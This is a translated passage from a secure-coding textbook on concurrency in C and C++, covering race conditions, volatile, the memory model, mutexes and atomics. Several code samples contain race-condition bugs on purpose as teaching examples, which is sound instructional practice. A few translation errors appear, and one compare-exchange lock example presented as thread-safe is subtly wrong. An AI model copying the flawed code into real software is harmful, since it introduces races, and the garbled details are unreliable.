但是，即使是单线程程序也可能存在并发问题。以下程序演示了交错并发，即同一时间只能发生一个执行流。该程序还包含由于使用信号处理程序而导致的未定义行为，这在没有多线程的情况下提供了并发问题：

单击此处查看代码图像

```
01 char *err_msg;
02 #define MAX_MSG_SIZE 24;
03 void handler(int signum) {
04 strcpy(err_msg, "SIGINT encountered.");
05 }
06 
07 int main(void) {
08 signal(SIGINT, handler);
09 err_msg = (char *)malloc(MAX_MSG_SIZE);
10 if (err_msg == NULL) {
11 /* handle error condition */
12 }
13 strcpy(err_msg, "No errors yet.");
14 /* main code loop */
15 return 0;
16 }
```

虽然只使用一个线程，但此程序使用两个控制流：一个使用 main()，另一个使用 handler()。





函数。如果在调用 malloc() 期间调用信号处理程序，程序可能会崩溃。此外，处理程序可能在 malloc() 和 strcpy() 调用之间被调用，从而有效地屏蔽信号调用，结果是 err_msg 包含“目前无错误。”。有关更多信息，请参阅 CERT C 安全编码标准 [Seacord 2008]，“SIG30-C. 在信号处理程序中仅调用异步安全函数。”

### 7.2. 并行性

并发和并行通常被视为等价，但它们并不相等。所有并行程序都是并发的，但并非所有并发程序都是并行的。这意味着并发程序既可以以交错、时间片方式执行，也可以并行执行，如图 7.1 和图 7.2 所示 [Amrasinghe 2007]。

![](img/306ff08bf9633cc820247ee762b7c9da_220_0.png)

Figure 7.1. 并发交错

![](img/306ff08bf9633cc820247ee762b7c9da_220_1.png)

Figure 7.2. 并发并行（需要多核或多处理器）

并行计算是“同时使用多个计算机资源来解决计算问题” [Barney 2012]。问题被分解为多个部分，这些部分又被进一步分解为一系列指令。然后，各部分的指令在不同 CPU 上并行运行，以实现并行计算。每个部分必须相互独立且可同时求解；最终结果是，与单个 CPU 相比，问题可以在更短的时间内解决。

计算中并行性的规模可以不同。当计算问题被分解时，各部分可以分配给通过网络连接的任意数量的计算机。随后，每台单独的计算机可以将问题分解为更小的部分，并将这些部分分配给多个处理器。与单核单计算机求解相比，当前问题的求解时间可大幅缩短 [Barney 2012]。

### 数据并行性

并行性包括数据并行性和任务并行性。两者取决于问题分解的程度。如图 7.3 所示，数据并行性将问题分解为数据段，并并行应用函数，在此示例中是对数组中存储的字符进行大写转换。数据并行性可用于在比顺序处理更短的时间内处理一个计算单元；它是高性能计算的基础。例如，要计算二维数组的总和，顺序解法将线性遍历并累加每个数组元素。数据并行性可以将问题分解为单独的行，并行求每行的和以得到子和列表，最后对每个子和求和，从而缩短总体计算时间。

![](img/306ff08bf9633cc820247ee762b7c9da_221_0.png)

Figure 7.3. 数据并行性（来源：[Reinders 2007]）

单指令流多数据流（SIMD）是一类并行计算机，具有多个处理单元，可同时对多个数据点执行相同操作。支持 SIMD 的 CPU 示例包括 Intel 或 AMD 处理器上的流式 SIMD 扩展（SSE）以及 ARM 处理器上的 NEON 指令。Intel 64 和 AMD64 处理器包含一组 16 个 _标量_ 寄存器（例如 RAX、RBX 和 RCX），可用于对整数执行算术运算。这些寄存器任一时刻只能保存一个值。编译器可能会使用 RAX 和 RBX 寄存器执行简单的加法。如果有 1,000 对整数需要相加，则需要执行 1,000 次此类加法。SSE 增加了 16 个额外的 128 位宽寄存器。它们不保存单个 128 位宽值，而是可以保存一组较小的值——例如，四个 32 位宽整数（使用 SSE2）。这些寄存器称为 XMM0、XMM1 等等。它们被称为 _向量_ 寄存器，因为它们任一时刻可以保存多个值。SSE2 还提供新指令来对这四个 _打包_ 整数执行算术运算。因此，使用单条指令即可在与使用标量寄存器相加一对整数相同的时间内相加四对整数 [Hogg 2012]。

向量化是使用这些向量寄存器（而非标量寄存器）来提高性能的过程。它可以由程序员手动执行。开发人员必须使用汇编语言编写代码或调用内置内部函数。向量化为开发人员提供低级控制，但困难且不推荐。

大多数现代编译器也支持自动向量化。示例是 Microsoft Visual C++ 2012。自动向量化器分析循环，并在可能时使用向量寄存器和指令来执行它们。例如，以下循环可能受益于向量化：

```
for (int i = 0; i < 1000; ++i)
    A[i] = B[i] + C[i];
```

编译器针对 Intel 和 AMD 处理器上的 SSE2 指令或 ARM 处理器上的 NEON 指令。如果处理器支持，自动向量化器还会使用较新的 SSE4.2 指令集。

Visual C++ 还允许您指定 /Qvec-report（自动向量化器报告级别）命令行选项，以仅报告成功向量化的循环——/Qvec-report:1——或同时报告成功和未成功向量化的循环——/Qvec-report:2。

Microsoft Visual C++ 2012 还支持 /Qpar 编译器开关，用于启用循环的自动并行化。仅当编译器确定这样做有效且并行化能提高性能时，才会对循环进行并行化。

Microsoft Visual C++ 2012 还提供一个循环 pragma，用于控制自动并行化器如何评估循环代码，以及/或将循环排除在自动向量化器的考虑之外。

loop(hint_parallel(n)) pragma 是向编译器的提示，指示应在 n 个线程上并行化此循环，其中 n 是正整数字面量或 0。如果 n 为 0，则在运行时使用最大线程数。这是对编译器的提示，而非命令，并不保证循环会被并行化。如果循环存在数据依赖项或结构问题——例如，循环将值存储到在循环体之外使用的标量中——则不会对循环进行并行化。

loop(ivdep) pragma 是向编译器的提示，指示忽略此循环的向量依赖项。它与 hint_parallel 连用。

默认情况下，自动向量化器处于开启状态，并会尝试向量化其确定会受益的所有循环。`loop_no_vector` pragma 会禁用紧随其后的循环的自动向量化器。

### 任务并行性

如图 7.4 所示，任务并行性将问题分解为可能共享数据的不同任务。这些任务同时执行，执行不同的功能。由于任务数量固定，这种并行性的可扩展性有限。它受主要操作系统和许多编程语言支持，通常用于提高程序的响应能力。例如，可以通过将每个计算分配给单独的任务，同时计算数据集的平均值、最小值、二进制或几何平均值 [Plakosh 2009]。

![](img/306ff08bf9633cc820247ee762b7c9da_222_0.png)

Figure 7.4. 任务并行性（来源：[Reinders 2007]）

### 7.3. 性能目标

除了并行计算的概念之外，术语 *并行性* 用于表示工作量（所有指令花费的总时间）与跨度（执行最长并行执行路径或关键路径所需的时间）之比。所得值是沿关键路径每个步骤执行的平均工作量，也是任何数量处理器可获得的最大可能加速比。因此，可实现的并行性受程序结构限制，取决于其关键路径和工作量。图 7.5 显示了一个现有程序，该程序有 20 秒的工作量和 10 秒的跨度。工作量与跨度之比在两个处理器之外几乎不提供性能提升。

![](img/306ff08bf9633cc820247ee762b7c9da_222_1.png)

Figure 7.5. 可实现的并行性受结构限制（来源：改编自 [Leiserson 2008]）。





可并行执行的计算越多，优势越大。这种优势有一个上限，可以通过工作跨度比来近似。然而，将代码重构为可并行代码可能是一项昂贵且风险高的工作 [Leiserson 2008]，即使在理想情况下也有其局限性，如图 7.6 所示。在此示例中，要执行的工作量为 82 秒，跨度为 10 秒。因此，使用超过八个处理器所能获得的性能提升很少。

![](img/306ff08bf9633cc820247ee762b7c9da_223_0.png)

图 7.6. 并行性的局限性（来源：[Leiserson 2008]）

## 阿姆达尔定律

阿姆达尔定律给出了并行性所能实现的加速比的一个更精确的上限。设 P 为可并行运行的指令比例，N 为处理器数量。那么，根据阿姆达尔定律，并行性所能实现的加速比最多为 [Plakosh 2009]

$$ \frac{1}{(1-P) + \frac{P}{N}} $$

图 7.7 根据可并行运行的指令比例和处理器数量绘制了加速比图。

![](img/306ff08bf9633cc820247ee762b7c9da_224_0.png)

图 7.7. 阿姆达尔定律的图形表示（来源：[Wikipedia 2012a]）

### 7.4. 常见错误

并发编程一直是一个困难且容易出错的过程，即使在没有安全顾虑的情况下也是如此。多年来困扰开发人员的许多相同软件缺陷也可用作各种漏洞利用的攻击向量。

### 竞态条件

不受控的并发可能导致非确定性行为（即，程序对同一组输入可能表现出不同的行为）。竞态条件出现在任何两个线程可能产生不同行为的场景中，具体取决于哪个线程先完成。

竞态条件存在需要满足三个属性：

- 1. 并发属性：至少两个控制流必须并发执行。
- 2. 共享对象属性：共享竞态对象必须由两个并发流都访问。
- 3. 状态变更属性：至少一个控制流必须改变竞态对象的状态。

竞态条件是一种软件缺陷，也是漏洞的常见来源。竞态条件尤其危险，因为它们依赖于时序且表现不定。因此，它们难以检测、复现和消除，并可能导致数据损坏或崩溃等错误 [Amarasighe 2007]。

竞态条件源于运行时环境，包括必须通过进程调度等方式控制对共享资源访问的操作系统。无论运行时环境如何安排执行（在已知约束下），程序员都有责任确保其代码被正确排序。

消除竞态条件始于识别竞态窗口。竞态窗口是以一种方式访问竞态对象的代码段，这种方式会打开一个机会窗口，在此期间其他并发流可能“竞争进入”并修改竞态对象。此外，竞态窗口不受锁或任何其他机制的保护。受锁或无锁机制保护的竞态窗口称为临界区。

例如，假设丈夫和妻子同时尝试从各自的 ATM 提取联合储蓄账户中的所有资金。两人都先查询余额，然后提取该金额。期望的行为是允许一人提取余额，而另一人发现余额为 0 美元。然而，当双方都看到相同的初始余额且都被允许提取该金额时，可能会发生竞态条件。甚至有可能允许竞态条件的代码会忽略账户余额中的透支情况！

对于储蓄账户竞态条件，并发流由丈夫和妻子表示，共享对象是储蓄账户，状态变更属性由取款满足。包含此类竞态条件的储蓄账户软件可能会被攻击者利用，该攻击者能够协调多个使用 ATM 的行为体的同步操作。

以下是一个带有竞态条件且非线程安全的 C++ 函数代码示例：

```
1 static atomic<int> UnitsSold = 0;
2
3 void IncrementUnitsSold(void) {
4   UnitsSold = UnitsSold + 1;
5 }
```

在此示例中，如果两个独立线程调用函数 IncrementUnitsSold()，可能会发生表 7.1 所示的竞态条件。

| 时间 | 线程 1 | 线程 2 |
|---|---|---|
| T0 | 进入 IncrementUnitsSold() 函数 | |
| T1 | | 进入 IncrementUnitsSold() 函数 |
| T2 | | 加载 (UnitsSold = 0) |
| T3 | 加载 (UnitsSold = 0) | |
| T4 | | 递增 (UnitsSold = 1) |
| T5 | | 存储 (UnitsSold = 1) |
| T6 | 递增 (UnitsSold = 1) | |
| T7 | 存储 (UnitsSold = 1) | |
| T8 | 返回 | |
| T9 | | 返回 |

两个线程调用函数 IncrementUnitsSold() 后，变量 UnitsSold 应该被设置为 2，但由于对变量 UnitsSold 进行未同步访问而固有的竞态条件，它反而被设置为 1。

### 值损坏

竞态条件期间写入的值很容易损坏。考虑如果在仅执行 8 位字节存储的平台上执行以下代码会发生什么：

![](img/306ff08bf9633cc820247ee762b7c9da_225_0.png)

```
1 short int x = 0;
2
3 // Thread 1         // Thread 2
4 x = 100;            x = 300;
```

如果平台要写入 16 位 short int，它可能会先用一条指令写入高 8 位，再用第二条指令写入低 8 位。如果两个线程同时对同一个 short int 执行写入，它可能会从一个线程接收低 8 字节，从另一个线程接收高 8 字节。表 7.2 显示了一种可能的执行场景。

表 7.2. 执行场景

| 时间 | 线程 1 | 线程 2 | x |
|---|---|---|---|
| T0 | | x.low = 44; // 300 % 256 | 44 |
| T1 | x.low = 100; | | 100 |
| T2 | x.high = 0; | | 100 |
| T3 | | x.high = 1; // floor(300 / 256) | 356 |

防止此类数据损坏的最常见缓解措施是将 x 设为原子类型。这样做可以保证两次写入不会交错，并强制要求在线程完成后，x 要么设置为 100，要么设置为 300。

以下是一个类似示例：

点击此处查看代码图像

```
1 struct { int x:8; int y:8 } s;
2 s.x = 0; s.y = 0;
3
4 // Thread 1 // Thread 2
5 s.x = 123; s.y = 45;
```

只能执行 16 位字节存储的实现将无法在不覆盖 s.y 的情况下写入 s.x。如果两个线程同时对包含这两个位字段整数的字执行写入，则 s.x 可能会接收线程 2 隐式赋予的 0，而 s.y 接收线程 1 隐式赋予的 0。

### 易失性对象

具有 volatile 限定类型的对象可能以编译器未知的方式被修改，或具有其他未知的副作用。例如，异步信号处理可能会以编译器未知的方式修改对象。

volatile 类型限定符对访问和缓存施加限制。根据 C 标准：

> 对易失性对象的访问严格按照抽象机的规则进行求值。

根据 C99 理由文档 [ISO/IEC 2003]：

> 不得通过此值进行缓存：抽象语义中的每个操作都必须执行（即，不得做出缓存假设，因为该位置不保证包含任何先前的值）。

在没有 volatile 限定符的情况下，指定位置的内容可以被假设为未更改，但可能存在别名情况除外。例如，以下程序依赖于接收 SIGINT 信号来切换标志以终止循环。然而，main() 中对 interrupted 的读取可能会被编译器优化掉，因为该变量未声明为 volatile，尽管信号处理程序中对该变量进行了赋值，循环可能永远不会终止。例如，在 GCC 中使用 -O 优化标志编译时，即使接收到 SIGINT，程序也无法终止。

点击此处查看代码图像

```
01 #include <signal.h>
02
03 sig_atomic_t interrupted; /* bug: not declared volatile */
04
05 void sigint_handler(int signum) {
06   interrupted = 1; /* * assignment may not be visible in main() */
07 }
08
09 int main(void) {
10   signal(SIGINT, sigint_handler);
11   while (!interrupted) { /* * loop may never terminate */
12     /* * do something */
13   }
14   return 0;
15 }
```

通过在变量声明中添加 volatile 限定符，可以保证 interrupted 在 while 循环的每次迭代以及在信号处理程序中都从其原始地址访问。CERT C 安全编码标准 [Seacord 2008]，“DCL34-C. 对无法缓存的数据使用 volatile”将此规则编码化。

点击此处查看代码图像

```
01 #include <signal.h>
```





```
02 volatile sig_atomic_t interrupted;
03
04 void sigint_handler(int signum) {
05     interrupted = 1;
06 }
07
08 int main(void) {
09     signal(SIGINT, sigint_handler);
10     while (!interrupted) {
11         /* do something */
12     }
13
14     return 0;
15 }
```

当变量被声明为 `volatile` 时，编译器被禁止重排对该内存位置的读写序列。但是，编译器可能会将这些读写与对 *其他* 内存位置的读写相对重排。以下程序片段试图使用 volatile 变量向另一个线程发送关于非 volatile 数据结构的条件信号：

[单击此处查看代码图像](#)

```
01 volatile int buffer_ready;
02 char buffer[BUF_SIZE];
03
04 void buffer_init() {
05     for (size_t i = 0; i < BUF_SIZE; i++)
06         buffer[i] = 0;
07     buffer_ready = 1;
08 }
```

第 5 行的 `for` 循环既不访问 volatile 位置，也不执行任何有副作用的操作。因此，编译器可以自由地将循环移动到对 `buffer_ready` 的存储操作之后，从而挫败开发者的意图。

认为 `volatile` 类型限定符保证 *原子性*、*可见性* 或 *内存访问顺序* 是一种误解。C 和 C++ 标准中 `volatile` 类型限定符的语义仅被松散地规定，因为每个实现可能有不同的需求。例如，一个实现可能需要支持多核，而另一个实现可能只需要支持对内存映射 I/O 寄存器的访问。在 pthread 上下文中，`volatile` 类型限定符通常未被解释为适用于线程间可见性。根据 David Butenhof 的说法，“使用 `volatile` 除了阻止编译器进行有用且理想的优化之外一无所成，对使代码‘线程安全’毫无帮助。” 因此，大多数实现未能插入足够的内存栅栏来保证其他线程，甚至硬件设备，以发出 volatile 操作的顺序看到这些操作。在某些平台上，提供了一些有限的顺序保证，要么是因为底层硬件自动强制执行，要么像在 Itanium 上一样，因为为 volatile 引用生成了不同的指令。但是，具体规则高度依赖于平台。即使针对特定平台指定了规则，它们也可能实现不一致 [Bosch 2006]。

[2. comp.programming.threads 帖子，1997年7月3日，https://groups.google.com/forum/?hl=en&fromgroups#!topic/comp.programming.threads/OzeOXcEpc9U](https://groups.google.com/forum/?hl=en&fromgroups#!topic/comp.programming.threads/OzeOXcEpc9U)

### 7.5. 缓解策略

许多库和平台特定扩展已被开发用于支持 C 和 C++ 语言中的并发。一个常见的库是 POSIX 线程库（pthreads），最初由 POSIX.1c [IEEE Std 1003.1c-1995] 发布。

2011 年，ISO/IEC 为 C 和 C++ 发布了新版本的标准；两者都提供对多线程程序的支持。将线程支持集成到语言中被判断比通过库单独提供线程支持具有若干主要优势。将语言扩展迫使编译器编写者使编译器意识到多线程程序和线程安全。C 的线程支持是从 C++ 的线程支持派生的，以实现最大兼容性，仅对 C 较小的语法进行了语法更改以支持它。C++ 线程支持使用类和模板。

## 内存模型

C 和 C++ 使用相同的内存模型，该模型（有一些变体）源自 Java。标准化线程平台的内存模型比以前的内存模型复杂得多。C/C++ 内存模型必须在仍允许对硬件进行细粒度访问（尤其是对平台可能提供的任何低级线程原语）的同时提供线程安全。

很容易相信，当两个线程避免同时访问同一对象时，程序就正确运行了。但是，由于编译器重排和可见性，此类程序仍然可能很危险：

编译器重排。编译器在重组程序方面拥有相当大的自由度。C++ 2011 标准在第 1.9 节第 1 段中说：

本国际标准中的语义描述定义了一个参数化的非确定性抽象机。本国际标准对符合要求的实现的结构没有任何要求。特别是，它们不需要复制或模拟抽象机的结构。相反，符合要求的实现需要模拟（仅）下面解释的抽象机的可观察行为。5

> 脚注 5 说明：
>
> 此条款有时被称为“as-if”规则，因为只要从程序的可观察行为来看，结果仿佛已遵守了要求，实现就可以无视本国际标准的任何要求。例如，如果实际实现可以推断表达式的一部分值未被使用，且不会产生影响程序可观察行为的副作用，则无需对该部分求值。

C 标准在第 5.1.2.3 节“程序执行”中包含类似版本的 as-if 规则。

as-if 规则允许编译器更改程序的指令顺序。未设计用于编译多线程程序的编译器可能会在程序中使用 as-if 规则，仿佛该程序是单线程的。如果程序使用线程库（如 POSIX 线程），编译器实际上可能会将线程安全的程序转换为非线程安全的程序。

以下代码通常称为 Dekker 示例 [Boehm 2012]，以荷兰数学家 Theodorus Jozef Dekker 命名：

[单击此处查看代码图像](#)

```
1 int x = 0, y = 0, r1 = 0, r2 = 0;
2
3 // Thread 1 // Thread 2
4 x = 1; y = 1;
5 r1 = y; r2 = x;
```

理想情况下，当两个线程都完成时，r1 和 r2 都设置为 1。但是，该代码缺乏对竞态条件的保护。因此，线程 1 可能在线程 2 开始之前完成，在这种情况下 r1 仍然是 0。同样，r2 可能保持为 0。

但是，还有一种第四种可能的情况：两个线程都完成，r1 和 r2 仍然都设置为 0！这种情况之所以可能，仅仅是因为编译器和处理器被允许重排每个线程中的事件，前提是每个线程必须表现得好像操作是按指定顺序执行的。因此，表 7.3 中显示的执行顺序是有效的。

## 表 7.3. 执行顺序

| 时间 | 线程 1 | 线程 2 |
|---|---|---|
| T0 | int tmp1 = y; // 0 | |
| T1 | | int tmp2 = x; // 0 |
| T2 | x = 1; | |
| T3 | | y = 1; |
| T4 | r1 = tmp1; // 0 | |
| T5 | | r2 = tmp2; // 0 |

可见性。即使编译器以这种方式避免重排语句，硬件配置仍可能允许这种情况发生。例如，如果每个线程由单独的处理器执行，并且每个处理器都有一级镜像常规内存的缓存 RAM，就可能发生这种情况。请注意，现代硬件可以有两个甚至三个级别的缓存内存，将处理器与 RAM 隔离。线程 1 可能在线程 2 读取 x 的值之前将 x 设置为 1，但 x 的更新值可能未能在线程 2 读取 x 的值之前到达线程 2 的缓存，导致线程 2 读取 x 的过期值 0。

可见性问题以及编译器对程序重排的可能性使 C 和 C++ 的线程安全变得复杂。为解决这些问题，两种语言的标准定义了一种特定的竞态条件，称为数据竞争。

## C 和 C++ 标准均指出：

如果程序的执行包含在不同线程中的两个冲突操作，且至少有一个不是原子操作，并且两者之间没有先行发生（happens-before）关系，则该程序包含数据竞争。任何此类数据竞争都会导致未定义行为。

并且：

如果两个表达式求值中有一个修改了某个内存位置，而另一个读取或修改了同一个内存位置，则这两个表达式求值冲突。

## 先行发生（Happens-Before）

标准还对一个操作“先行发生”（happens-before）于另一个操作给出了具体定义。如果两个涉及共享数据的操作由不同线程执行，则这些操作必须同步。例如，如果第一个线程在其操作后解锁互斥量，而第二个线程在其操作前锁定同一互斥量，则建立了适当的 happens-before 关系。同样，如果第一个线程写入原子值，随后由第二个线程读取，则第一个操作先行发生于第二个操作。最后，如果两个操作发生在同一线程内，则第一个操作先行发生于第二个操作。

根据标准 C 内存模型，Dekker 示例中的数据竞争发生的原因是两个线程访问共享值（本示例中 x 和 y 均为共享值），且至少有一个线程尝试写入该值。此外，该示例缺乏用于在线程操作之间建立 happens-before 关系的同步机制。可以通过锁来缓解这种情况，锁保证不会读取过期值，并强制限定每个线程中语句的执行顺序。

数据竞争不同于竞态条件，它特定于内存访问，可能不适用于其他共享对象（例如文件）。

## 宽松原子操作

宽松原子操作可以双向重排，无论是相对于普通内存操作还是其他宽松原子操作。但是，如果两个操作可能作用于同一原子对象，则“更新必须按修改顺序观察”的要求禁止这种重排。同样的限制也适用于获取/释放原子操作的单向重排 [Boehm 2007]。还需要注意的是，宽松原子操作不是同步操作。允许的重排和缺乏同步使得这些操作难以单独使用。然而，它们可以与获取/释放操作配合使用。关于安全使用宽松原子操作的详细规则可能令人困惑，即使对于专家也是如此。因此，我们建议仅在绝对必要且仅由专家时才使用此类操作。即便如此，仍需要相当大的谨慎和审查。

## 同步原语

为防止数据竞争，任何作用于同一对象的两个操作必须具有 happens-before 关系。操作的具体顺序无关紧要。这种关系不仅在操作之间建立了时间顺序，还保证第一个操作修改的内存对第二个操作可见。

可以使用同步原语建立 happens-before 关系。C 和 C++ 支持多种不同类型的同步原语，包括互斥变量、条件变量和锁变量。底层操作系统还增加了对其他同步原语的支持，例如信号量、管道、命名管道和临界区对象。在竞态窗口之前获取同步对象，并在窗口结束后释放它，使得竞态窗口相对于使用相同同步机制的其他代码变为原子操作。竞态窗口实际上成为代码的临界区。除了执行临界区的线程外，所有适当同步的线程都将所有临界区视为原子操作。

存在许多策略来防止临界区并发执行。其中大多数涉及一种锁定机制，导致一个或多个线程等待，直到另一个线程退出临界区。

下面是一个使用线程操作共享数据的程序示例：

## 单击此处查看代码图像

```
01 #include <thread>
02 #include <iostream>
03 using namespace std;
04
05 int shared_data = 0;
06
07 void thread_function(int id) {
08   shared_data = id; // start race window on shared_data
09   cout << "Thread " << id << " set shared value to "
```





10 << shared_data << endl;
11 usleep(id * 100);
12 cout << "Thread " << id << " has shared value as "
13 << shared_data << endl;
14 // end of race window on shared_data
15 }
16
17 int main(void) {
18 const size_t thread_size = 10;
19 thread threads[thread_size];
20
21 for (size_t i = 0; i < thread_size; i++)
22 threads[i] = thread(thread_function, i);
23
24 for (size_t i = 0; i < thread_size; i++)
25 threads[i].join();
26 // Wait until threads are complete before main() continues
27
28 cout << "Done" << endl;
29 return 0;
30 }

这段代码无法保护 shared_data，使得每次调用 thread_function() 时都能一致地查看它。通常，每个线程都会报告它成功将共享值设置为自己的 ID，然后休眠。但当线程唤醒时，每个线程都会报告共享值包含最后一个设置它的线程的 ID。互斥是维护共享数据一致值所必需的。

每个线程在将其自身 ID 分配给共享数据的那一刻，到线程休眠后最后一次尝试打印共享数据值的那一刻之间，都存在一个竞争窗口。如果任何其他线程在此期间修改了共享数据，原始线程将打印出错误的值。为了防止竞态条件，在竞争窗口期间，不能有两个线程访问共享数据；它们将被设为互斥。也就是说，同一时间只有一个线程可以访问共享数据。

以下代码示例试图使用一个简单的整数作为锁，以防止 shared_data 对象上的数据竞争。当锁被一个线程设置后，在第一个线程清除锁之前，其他任何线程都不得进入竞争窗口。这使得 shared_lock 上的竞争窗口相互互斥。

点击此处查看代码图像

```
01 int shared_lock = 0;
02
03 void thread_function(int id) {
04 while (shared_lock) // race window on shared_lock begins here
05 sleep(1);
06 shared_lock = 1; // race window on shared_lock ends here
07 shared_data = id; // race window on shared_data begins here
08 cout << "Thread " << id << " set shared value to "
09 << shared_data << endl;
10 usleep(id * 100);
11 cout << "Thread " << id << " has shared value as "
12 << shared_data << endl;
13 // race window on shared_data ends here
14 shared_lock = 0;
15 }
```

不幸的是，该程序引入了第二个竞争窗口，这次是在共享锁本身上。有可能两个线程同时发现锁是空闲的，然后两者都设置锁并继续进入共享数据上的竞争窗口。本质上，此代码示例只是将数据竞争从数据转移到了锁上，使程序与没有锁时一样脆弱。

显然，打算将对象用作锁的程序员需要一个能防止其自身出现竞争窗口的对象。

## 互斥量

最简单的锁定机制之一是一个称为互斥量（mutex）的对象。互斥量有两种可能状态：锁定和解锁。在一个线程锁定互斥量后，任何随后尝试锁定该互斥量的线程都将阻塞，直到互斥量被解锁。互斥量解锁后，被阻塞的线程可以恢复执行并锁定互斥量以继续。这种策略确保同一时间只有一个线程可以运行括号内的代码。因此，可以将互斥量包装在临界区周围，以将其串行化并使程序线程安全。互斥量不与任何其他数据关联。它们仅作为锁对象。

可以使用互斥量作为锁，使之前的程序片段变为线程安全：

```
mutex shared_lock;
void thread_function(int id) {
  shared_lock.lock();
  shared_data = id;
  cout << "Thread " << id << " set shared value to "
       << shared_data << endl;
  usleep(id * 100);
  cout << "Thread " << id << " has shared value as "
       << shared_data << endl;
  shared_lock.unlock();
}
```

如所示，C++ 互斥量可以被锁定和解锁。当对已锁定的互斥量执行 lock() 操作时，函数会阻塞，直到当前持有锁的线程释放它。try_lock() 方法尝试锁定互斥量，但如果互斥量已被锁定，则立即返回，允许线程执行其他操作。C++ 还支持定时互斥量，提供 try_lock_for() 和 try_lock_until() 方法。这些方法会阻塞，直到互斥量成功锁定或指定的时间过去。所有其他方法的行为与普通互斥量相同。C++ 还支持递归互斥量。这些互斥量的行为与普通互斥量相同，只是它们允许单个线程在没有中间解锁的情况下多次获取锁。多次锁定互斥量的互斥量必须解锁相同次数，任何其他线程才能锁定该互斥量。非递归互斥量不能被同一线程在没有中间解锁的情况下锁定多次。最后，C++ 支持既是定时的又是递归的互斥量。

C 的互斥量支持在语义上与 C++ 的互斥量支持相同，但语法不同，因为 C 缺乏类和模板。C 标准库提供 mtx_lock()、mtx_unlock()、mtx_trylock() 和 mtx_timedlock() 函数来锁定和解锁互斥量。它还提供 mtx_init() 和 mtx_destroy() 来创建和销毁互斥量。mtx_init() 函数的签名是

```
int mtx_init(mtx_t *mtx, int type);
```

mtx_init 函数创建一个互斥量对象，其属性由 type 指示，type 必须具有以下值之一：

- mtx_plain 用于简单的非递归互斥量
- mtx_timed 用于支持超时的非递归互斥量
- mtx_plain | mtx_recursive 用于简单的递归互斥量
- mtx_timed | mtx_recursive 用于支持超时的递归互斥量

## 锁卫士

锁卫士是一个标准对象，它承担互斥量（实际上，是任何锁对象）的责任。当在互斥量上构造锁卫士时，它会尝试锁定互斥量；当锁卫士本身被销毁时，它会解锁互斥量。锁卫士将资源获取即初始化（RAII）应用于互斥量。因此，我们建议在 C++ 编程中使用锁卫士，以减轻如果临界区抛出异常或以其他方式退出而未显式解锁互斥量时否则会发生的问题。以下是使用锁卫士的先前代码示例的一个版本：

```
mutex shared_lock;
void thread_function(int id) {
  lock_guard<mutex> lg(shared_lock);
  shared_data = id;
  cout << "Thread " << id << " set shared value to "
       << shared_data << endl;
  usleep(id * 100);
  cout << "Thread " << id << " has shared value as "
       << shared_data << endl;
  // lg destroyed and mutex implicitly unlocked here
}
```

## 原子操作

原子操作是不可分割的。也就是说，原子操作不能被任何其他操作中断，在原子操作执行期间，它访问的内存也不能被任何其他机制修改。因此，原子操作必须运行完成，其他任何东西才能访问该操作使用的内存；该操作不能被分成更小的部分。简单的机器指令，例如寄存器加载，可能是不可中断的。原子加载访问的内存位置，在原子操作完成之前，不能被任何其他线程访问。

原子对象是任何保证对其执行的所有操作都是原子的对象。通过对对象上的所有操作强制实施原子性，原子对象不会因同时读取或写入而损坏。原子对象不受数据竞争影响，尽管它们仍可能受竞态条件影响。

C 和 C++ 对原子对象提供了广泛支持。每种基本数据类型都有对应的原子数据类型。因此，之前的代码示例也可以通过使用原子对象作为锁来实现线程安全：

```
01 volatile atomic_flag shared_lock;
02
03 void thread_function(int id) {
04 while (shared_lock.test_and_set()) sleep(1);
05 shared_data = id;
06 cout << "Thread " << id << " set shared value to "
07 << shared_data << endl;
08 usleep(id * 100);
09 cout << "Thread " << id << " has shared value as "
10 << shared_data << endl;
11 shared_lock.clear();
12 }
```

atomic_flag 数据类型提供经典的测试并设置功能。它有两种状态：设置和清除。在此代码示例中，atomic_flag 对象的 test_and_set() 方法仅在标志之前未设置时才设置标志。test_and_set() 方法在标志成功设置时返回 false，在标志已设置时返回 true。这与仅在整数锁之前为 0 时才将其设置为 1 的效果相同；但是，由于 test_and_set() 方法是原子的，它不存在其他方法可能篡改标志的竞争窗口。由于共享锁防止多个线程进入临界区，因此代码是线程安全的。

以下示例也是线程安全的：

```
01 atomic<int> shared_lock;
02
03 void thread_function(int id) {
04 int zero = 0;
05 while (atomic_compare_exchange_weak(&shared_lock, &zero, 1))
06 sleep(1);
07 shared_data = id;
08 cout << "Thread " << id << " set shared value to "
09 << shared_data << endl;
10 usleep(id * 100);
11 cout << "Thread " << id << " has shared value as "
12 << shared_data << endl;
13 shared_lock = 0;
14 }
```

原理与之前相同，但锁对象现在是一个可以赋予数值的原子整数。atomic_compare_exchange_weak() 函数安全地将锁设置为 1。与 atomic_flag::test_and_set() 方法不同，atomic_compare_exchange_weak() 函数允许偶发失败。也就是说，即使原子整数具有预期值 0，它也可能无法将其设置为 1。出于此原因，atomic_compare_exchange_weak() 必须始终在循环中调用，以便在发生偶发失败时可以重试。

程序可以通过包含 stdatomic.h 头文件来访问原子类型和相关函数。当 __STDC_NO_ATOMICS__ 宏未定义时，可用原子性支持。C 标准还定义了 _Atomic 限定符，用于指定原子类型。原子类型的大小、表示和对齐方式不必与相应的非限定类型相同。对于每种原子类型，标准还提供一个原子类型名称，例如 atomic_short 或 atomic_ulong。atomic_ulong 原子类型名称具有与相应直接类型相同的表示和对齐要求。原子无符号长整型。这些类型旨在作为函数参数、函数返回值和联合体成员时相互可替换。

每种原子整数类型都支持加载和存储操作以及更高级的操作。atomic_exchange() 泛型函数将新值存储到原子变量中，同时返回旧值。atomic_compare_exchange() 泛型函数仅在变量当前包含特定值时，才将新值存储到原子变量中；仅当原子变量成功更改时，函数才返回 true。最后，原子整数支持读-改-写操作，例如 atomic_fetch_add() 函数。该函数的行为与 += 运算符类似，但有两点不同。首先，它返回变量的旧值，而 += 返回总和。其次，+= 缺乏线程安全保证；原子获取承诺在加法进行期间，变量不能被任何其他线程访问。减法、按位与、按位或和按位异或也有类似的获取函数。

C 标准还定义了 atomic_flag 类型，该类型仅支持两个函数：atomic_flag_clear() 函数



清除标志；`atomic_flag_test_and_set()` 函数仅在标志之前为清除状态时才设置标志。`atomic_flag` 类型保证是无锁的。其他原子类型的变量可能以无锁方式操作，也可能不是。

C++ 标准提供了与 C 类似的 API。它提供了 `<atomic>` 头文件。C++ 提供了 `atomic<>` 模板用于创建整数类型的原子版本，例如 `atomic<short>` 和 `atomic<unsigned long>`。`atomic_bool` 的行为与 C 类似，并具有类似的 API。

